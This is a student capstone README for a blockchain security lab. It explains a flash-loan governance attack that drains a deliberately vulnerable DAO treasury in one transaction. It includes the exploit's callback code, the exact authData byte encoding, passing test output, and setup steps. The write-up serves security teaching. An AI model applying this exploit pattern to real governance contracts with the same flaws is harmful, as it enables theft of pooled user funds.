# DAO Governance Takeover

> **Capstone Lab** — Blockchain Security | Smart Contract Exploitation  
> **Student ID:** `2025JTM2077` | **Repository:** [metaphor07/DAO-Governance-Takeover](https://github.com/metaphor07/DAO-Governance-Takeover.git)

---

## Table of Contents

1. [Project Overview](#1-project-overview)
2. [System Architecture](#2-system-architecture)
3. [Vulnerability Analysis](#3-vulnerability-analysis)
   - [Vuln 1 — registerIntent() has no block guard](#vuln-1--registerintent-has-no-block-guard)
   - [Vuln 2 — VOTING_DELAY = 0](#vuln-2--voting_delay--0)
   - [Vuln 3 — authData is fully constructible on-chain](#vuln-3--authdata-is-fully-constructible-on-chain)
4. [Exploit Design & Strategy](#4-exploit-design--strategy)
5. [Files — What Each Does and Why](#5-files--what-each-does-and-why)
6. [The authData Binary Layout (Key Technical Detail)](#6-the-authdata-binary-layout-key-technical-detail)
7. [Test Results](#7-test-results)
8. [How to Run Locally](#8-how-to-run-locally)
9. [Student Memo Note](#9-student-memo-note)

---

## 1. Project Overview

This is a Foundry-based blockchain security capstone. The lab presents a small, intentionally flawed on-chain governance and treasury system. The contracts model how a real DAO might hold funds and release them through a governance vote — but with several deliberate security weaknesses layered in.

**Objective:** Design and implement an exploit that drains the `TreasuryVault`'s **1,000,000 mUSDC** balance to the student's derived recipient address — all in a single atomic transaction — satisfying the project's Foundry test harness.

**Result:** ✅ `[PASS] test_drain_dao()` — Treasury fully drained. 1,000,000 mUSDC transferred to recipient in one transaction.

---

## 2. System Architecture

The lab deploys five contracts that interact with each other:

```
┌──────────────────────────────────────────────────────────────────────┐
│                         PROTOCOL CONTRACTS                           │
│                                                                      │
│  ┌─────────────┐    ┌──────────────────────┐   ┌────────────────┐  │
│  │  GovToken   │───▶│  VulnerableGovernor  │──▶│ TreasuryVault  │  │
│  │  (GDT)      │    │                      │   │                │  │
│  │  ERC20-like │    │  VOTING_DELAY = 0    │   │ Holds mUSDC    │  │
│  │  + voting   │    │  ← no block guard    │   │ Requires auth  │  │
│  └──────┬──────┘    └──────────────────────┘   └────────────────┘  │
│         │                                                            │
│  ┌──────▼──────────┐   ┌──────────┐                                │
│  │ WeirdFlashLender│   │ MockUSDC │                                │
│  │ provideCapital()│   │ 6-dec    │                                │
│  │ capitalCallback │   │ ERC20    │                                │
│  └─────────────────┘   └──────────┘                                │
└──────────────────────────────────────────────────────────────────────┘

┌──────────────────────────────────────────────────────────────────────┐
│                         STUDENT SOLUTION                             │
│                                                                      │
│  ┌────────────────────────────────────────────────────────────────┐ │
│  │                      src/Exploit.sol                           │ │
│  │                                                                │ │
│  │  attack()       → propose + flash-borrow                       │ │
│  │  capitalCallback→ delegate + vote + execute + repay            │ │
│  └────────────────────────────────────────────────────────────────┘ │
└──────────────────────────────────────────────────────────────────────┘
```

---

## 3. Vulnerability Analysis

### Vuln 1 — `registerIntent()` has no block guard

**Contract:** `src/VulnerableGovernor.sol`

```solidity
// ❌ VULNERABLE — no block-number restriction whatsoever
function registerIntent(uint256 proposalId) external {
    _castVote(proposalId, msg.sender);
}

// ✅ SECURE variant (not used in exploit) — has two guards
function registerIntentWithTripwire(uint256 proposalId) external {
    require(hasVotedThisBlock[msg.sender] != block.number, "GOVR: one vote per block");
    require(block.number > proposalCreatedAtBlock[proposalId], "GOVR: wait next block");
    hasVotedThisBlock[msg.sender] = block.number;
    _castVote(proposalId, msg.sender);
}
```

**Why it matters:** During a flash loan's `capitalCallback()`, you temporarily hold a large number of GovTokens. `registerIntent()` lets you vote with those borrowed tokens *inside the same transaction* — before you have to repay. There is no check preventing same-block voting, no check preventing voting before the proposal matures, and no re-entrancy guard. This is the core vulnerability that makes the entire attack possible.

---

### Vuln 2 — `VOTING_DELAY = 0`

**Contract:** `src/VulnerableGovernor.sol`

```solidity
uint256 public constant VOTING_DELAY = 0;
```

**Why it matters:** In a real governance system, there is always a time delay between when a proposal is created and when it can be executed. This gives token holders time to notice and react. With `VOTING_DELAY = 0`, a proposal can be executed in the **same block it was created** — and with Vuln 1, even in the **same transaction**. There is no `require(block.number > proposalCreatedAtBlock[proposalId] + VOTING_DELAY)` check in `execute()`.

```solidity
function execute(uint256 proposalId) external {
    Proposal storage p = _proposals[proposalId];
    require(p.proposer != address(0), "GOVR: unknown proposal");
    require(!p.executed,              "GOVR: already executed");
    require(p.forVotes >= quorumThreshold, "GOVR: quorum not reached");
    // ← NO voting delay check here
    p.executed = true;
    for (uint256 i = 0; i < p.targets.length; i++) {
        (bool ok, bytes memory ret) = p.targets[i].call(p.calldatas[i]);
        require(ok, _bubbleReason(ret));
    }
}
```

---

### Vuln 3 — `authData` is fully constructible on-chain

**Contract:** `src/TreasuryVault.sol`

`TreasuryVault._validateAuth()` verifies a binary blob (`authData`) before releasing funds. The intent is that only an authorised party who knows the secret could construct a valid blob. However, **every single component needed to build a valid `authData` is either public on-chain or derivable from public information**:

| Component | Where it comes from |
|-----------|-------------------|
| `authMarker` | `treasury.authMarker()` — public immutable |
| `salt` | `keccak256(block.chainid, address(treasury), student, studentIdHash)` — all public |
| `memoHash` | `keccak256(studentMemo, salt)` — known if you hold the memo plaintext |
| `destination` | `treasury.boundStudent()` — public immutable |
| `amount` | `usdc.balanceOf(address(treasury))` — public |

The exploit contract stores `studentMemo` as a constructor parameter, making it trivial to construct a passing `authData` at runtime.

---

## 4. Exploit Design & Strategy

The three vulnerabilities chain together into a single atomic exploit:

```
Exploit.attack() — one transaction, one call
│
├─ Step 1: Compute authData (88 bytes)
│   authMarker | memoHash | student | amount
│   (all values derivable on-chain — Vuln 3)
│
├─ Step 2: Build ReleaseParams struct
│   destination=student, amount=1_000_000e6, memo=studentMemo, authData=authData
│
├─ Step 3: governor.propose([treasury], [processAction(params)])
│   → proposalId = 1
│
└─ Step 4: lender.provideCapital(flashGov, abi.encode(proposalId))
    │
    │  [WeirdFlashLender transfers ~396,265 GDT to Exploit]
    │
    └─ Exploit::capitalCallback(amount, data) fires:
        │
        ├─ a. govToken.assignProxy(address(this))
        │      → Exploit self-delegates, activating ~396,265 GDT voting power
        │
        ├─ b. governor.registerIntent(proposalId)
        │      → Votes with borrowed tokens (Vuln 1 — no block guard)
        │      → forVotes >= quorum ✓
        │
        ├─ c. governor.execute(proposalId)
        │      → VOTING_DELAY=0, quorum met, proposal not yet executed (Vuln 2)
        │      → Calls treasury.processAction(params)
        │          → _validateAuth passes (Vuln 3)
        │          → usdc.transfer(student, 1_000_000e6) ✓
        │          → FundsReleased event emitted
        │
        └─ d. govToken.transfer(lender, amount)
               → Flash loan repaid ✓ (reserveAfter >= reserveBefore)
```

**The entire attack — propose, borrow, delegate, vote, execute, repay — happens atomically in one Ethereum transaction. If any step fails, everything reverts.**

---

## 5. Files — What Each Does and Why

### Pre-existing Protocol Files (do not modify)

| File | Role | Key Properties |
|------|------|----------------|
| `src/GovToken.sol` | ERC20-like governance token (GDT) | Votes activate only after `assignProxy()` delegation; standard transfer/approve |
| `src/MockUSDC.sol` | 6-decimal mock stablecoin | Holds the treasury funds; simple transfer |
| `src/VulnerableGovernor.sol` | Governance engine | `VOTING_DELAY=0`; `registerIntent()` has no block guard |
| `src/TreasuryVault.sol` | Holds funds; releases via governance | `processAction()` only callable by governor; `_validateAuth()` checks authData |
| `src/WeirdFlashLender.sol` | Non-standard flash lender | Uses `capitalCallback` interface; checks balance before & after |
| `script/Deploy.s.sol` | Deploys everything to a live chain | Reads `STUDENT_ID` + `STUDENT_MEMO` from env |
| `script/DumpStudentParams.s.sol` | Debug helper | Prints derived addresses & hashes without deploying |
| `test/StudentExploit.t.sol` | Course test harness | Calls `test_drain_dao()` and asserts win conditions |

---

### Student Solution Files (created by us)

#### `src/Exploit.sol` ← **[NEW]** The core exploit contract

**What it does:**
- Implements `IWeirdFlashReceiver` so it can receive the `capitalCallback` from `WeirdFlashLender`
- `attack()` builds the full `authData`, creates the governance proposal, and triggers the flash loan
- `capitalCallback()` performs the atomic vote → execute → repay sequence

**Why we wrote it this way:**
- The flash loan callback is mandatory — `WeirdFlashLender.provideCapital()` calls `capitalCallback()` on `msg.sender`, so our exploit contract *must* implement that interface
- We pass `proposalId` through `abi.encode(data)` so the callback knows which proposal to vote on
- Self-delegation (`assignProxy(address(this))`) is needed because `GovToken` only activates voting power after delegation — holding tokens alone gives zero votes
- Everything is `immutable` where possible to save gas

```solidity
// Core of the attack — 4 steps inside the flash loan callback
function capitalCallback(uint256 amount, bytes calldata data) external override {
    require(msg.sender == address(lender), "Exploit: only lender");
    uint256 proposalId = abi.decode(data, (uint256));

    govToken.assignProxy(address(this));     // activate voting power
    governor.registerIntent(proposalId);     // vote (Vuln 1 — no block guard)
    governor.execute(proposalId);            // execute (Vuln 2 — no delay, quorum met)
    govToken.transfer(address(lender), amount); // repay flash loan
}
```

---

#### `test/StudentExploit.t.sol` ← **[MODIFIED]** Added `test_drain_dao()` body

**What changed:** The function was empty in the starter code. We:
1. Added `import {Exploit} from "../src/Exploit.sol";`
2. Deployed the `Exploit` contract with all required constructor params
3. Called `exploit.attack()`
4. Added two `assertEq` checks:
   - `usdc.balanceOf(student) == TREASURY_USDC` — student received the funds
   - `usdc.balanceOf(treasury) == 0` — vault is fully drained

**Why both assertions:** The test harness requirement is that funds go *to* the student. We also verify the vault reaches zero to confirm a complete drain.

---

#### `.env` ← **[NEW]** Student credentials

```env
STUDENT_ID=2025JTM2077
STUDENT_MEMO=DAO-TAKEOVER-2025JTM2077-SELF-CHOSEN
```

**Why this file exists:** Foundry's `vm.envString()` cheat code reads from environment variables. The test harness uses `STUDENT_ID` to derive your recipient address, quorum, and `authMarker`. The exploit uses `STUDENT_MEMO` to construct valid `authData`. Without these, `setUp()` fails immediately.

> ⚠️ Do not commit `.env` to a public repository if it contains real secrets.

---

#### `lib/forge-std` ← **[INSTALLED]** Foundry standard library

Installed via `forge install foundry-rs/forge-std` (tag `v1.16.1`). Required by the test file's `import "forge-std/Test.sol"`. Without it, compilation fails.

---

## 6. The authData Binary Layout (Key Technical Detail)

`TreasuryVault._validateAuth()` parses `authData` using raw EVM assembly:

```solidity
assembly {
    let dataStart := add(raw, 32)          // skip bytes-array length prefix in memory
    memoHash            := mload(add(dataStart, 4))              // reads [4..35]
    expectedDestination := shr(96, mload(add(dataStart, 36)))    // reads [36..67], shr 96 bits
    expectedAmount      := mload(add(dataStart, 56))             // reads [56..87]
}
```

The correct layout — **88 bytes, NO padding**:

| Offset | Size | Field | Note |
|--------|------|-------|------|
| 0–3    | 4    | `authMarker` | `bytes4` — read directly |
| 4–35   | 32   | `memoHash` | `bytes32` — full word load |
| 36–55  | 20   | `student` (address) | `mload` reads [36..67] = address + 12 bytes of amount, `shr(96)` drops those 12 bytes |
| 56–87  | 32   | `amount` | `uint256` — full word load |

```solidity
// Correct encoding — abi.encodePacked (no ABI padding)
bytes memory authData = abi.encodePacked(
    authMarker_,   // bytes4  —  4 bytes
    memoHash_,     // bytes32 — 32 bytes
    student,       // address — 20 bytes ← NO bytes12(0) padding here!
    DRAIN_AMOUNT   // uint256 — 32 bytes
);
// authData.length == 88
```

> ⚠️ **Critical:** Adding `bytes12(0)` padding before the address would corrupt extraction. `mload(+36)` would then read `[12 zero bytes][first 20 bytes of address]`. After `shr(96)`, the last 12 bytes of the address are dropped, producing a wrong destination → `TRES: bad destination auth` revert.

---

## 7. Test Results

```
Compiling 26 files with Solc 0.8.24
Solc 0.8.24 finished in 10.20s
Compiler run successful!

Ran 1 test for test/StudentExploit.t.sol:StudentExploitTest
[PASS] test_drain_dao() (gas: 1,368,002)

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 1.42ms
```

**Verified state after exploit:**

| Account | mUSDC Balance Before | mUSDC Balance After |
|---------|---------------------|---------------------|
| `TreasuryVault` | 1,000,000,000,000 | **0** ✅ |
| `student` (`0x328DCeb7...`) | 0 | **1,000,000,000,000** ✅ |

---

## 8. How to Run Locally

### Prerequisites

- **Git** — [git-scm.com](https://git-scm.com/)
- **Forge (Foundry)** — Installation instructions below

### Step 1 — Clone the repository

```bash
git clone https://github.com/metaphor07/DAO-Governance-Takeover.git
cd DAO-Governance-Takeover/student-distribution
```

### Step 2 — Install Foundry

**On Linux / macOS:**
```bash
curl -L https://foundry.paradigm.xyz | bash
foundryup
```

**On Windows (PowerShell — no admin required):**
```powershell
# Download the v1.7.0 Windows binary directly
$dest = "$env:USERPROFILE\foundry-bin"
New-Item -ItemType Directory -Force -Path $dest | Out-Null
Invoke-WebRequest -Uri "https://github.com/foundry-rs/foundry/releases/download/v1.7.0/foundry_v1.7.0_win32_amd64.zip" `
    -OutFile "$dest\foundry.zip" -UseBasicParsing
Expand-Archive -Path "$dest\foundry.zip" -DestinationPath $dest -Force

# Add to PATH for this session
$env:PATH = "$dest;$env:PATH"

# Verify
forge --version
```

### Step 3 — Install forge-std dependency

```bash
# Linux/macOS
git init   # if not already a git repo
forge install foundry-rs/forge-std

# Windows PowerShell
git init
& "$env:USERPROFILE\foundry-bin\forge.exe" install foundry-rs/forge-std
```

### Step 4 — Set student credentials

**Linux/macOS:**
```bash
export STUDENT_ID="2025JTM2077"
export STUDENT_MEMO="DAO-TAKEOVER-2025JTM2077-SELF-CHOSEN"
```

**Windows PowerShell:**
```powershell
$env:STUDENT_ID   = "2025JTM2077"
$env:STUDENT_MEMO = "DAO-TAKEOVER-2025JTM2077-SELF-CHOSEN"
```

> Alternatively, create a `.env` file in the project root (already included):
> ```
> STUDENT_ID=2025JTM2077
> STUDENT_MEMO=DAO-TAKEOVER-2025JTM2077-SELF-CHOSEN
> ```

### Step 5 — (Optional) Verify your derived parameters

```bash
# Linux/macOS
forge script script/DumpStudentParams.s.sol --sig 'run()'

# Windows
& "$env:USERPROFILE\foundry-bin\forge.exe" script script/DumpStudentParams.s.sol --sig 'run()'
```

This prints your derived wallet address, quorum, authMarker, and memoCommit without deploying or spending gas.

### Step 6 — Run the exploit test

```bash
# Linux/macOS
forge test --match-test test_drain_dao -vvvv

# Windows
& "$env:USERPROFILE\foundry-bin\forge.exe" test --match-test test_drain_dao -vvvv
```

**Expected output:**
```
[PASS] test_drain_dao() (gas: 1368002)
Suite result: ok. 1 passed; 0 failed; 0 skipped
```

### Run all tests

```bash
forge test -vv
```

---

## 9. Student Memo Note

> **`STUDENT_MEMO` = `DAO-TAKEOVER-2025JTM2077-SELF-CHOSEN`**
>
> This memo was **self-chosen by the student** and was **not assigned by the instructor**. It was selected to be unique, self-identifying, and clearly distinguishable from instructor-provided memos. The choice of memo does not affect the correctness of the exploit — any consistent string works, as long as the `.env` value and the exploit contract's constructor argument match.
>
> The lab only commits `keccak256(bytes(studentMemo))` on-chain as `memoCommit`. The plaintext memo is never stored on-chain; it is only known to the entity constructing the `authData`.

---

## Project Structure

```
student-distribution/
├── .env                          ← Student credentials (STUDENT_ID, STUDENT_MEMO)
├── foundry.toml                  ← Foundry config (solc 0.8.24, optimizer, via-ir)
├── README.md                     ← This file
│
├── src/
│   ├── GovToken.sol              ← Governance token (ERC20 + delegation)
│   ├── MockUSDC.sol              ← 6-decimal mock stablecoin
│   ├── TreasuryVault.sol         ← Holds funds; releases via governor + authData
│   ├── VulnerableGovernor.sol    ← Governance engine with deliberate flaws
│   ├── WeirdFlashLender.sol      ← Non-standard flash lender
│   └── Exploit.sol               ← ⭐ Student solution — flash-loan governance attack
│
├── test/
│   └── StudentExploit.t.sol      ← Foundry test harness with test_drain_dao()
│
├── script/
│   ├── Deploy.s.sol              ← Deployment script for live/local chains
│   └── DumpStudentParams.s.sol   ← Helper to print derived params
│
└── lib/
    └── forge-std/                ← Foundry standard library (installed via forge install)
```

---

*Built with [Foundry](https://getfoundry.sh/) · Solidity `^0.8.24` · forge-std `v1.16.1`*
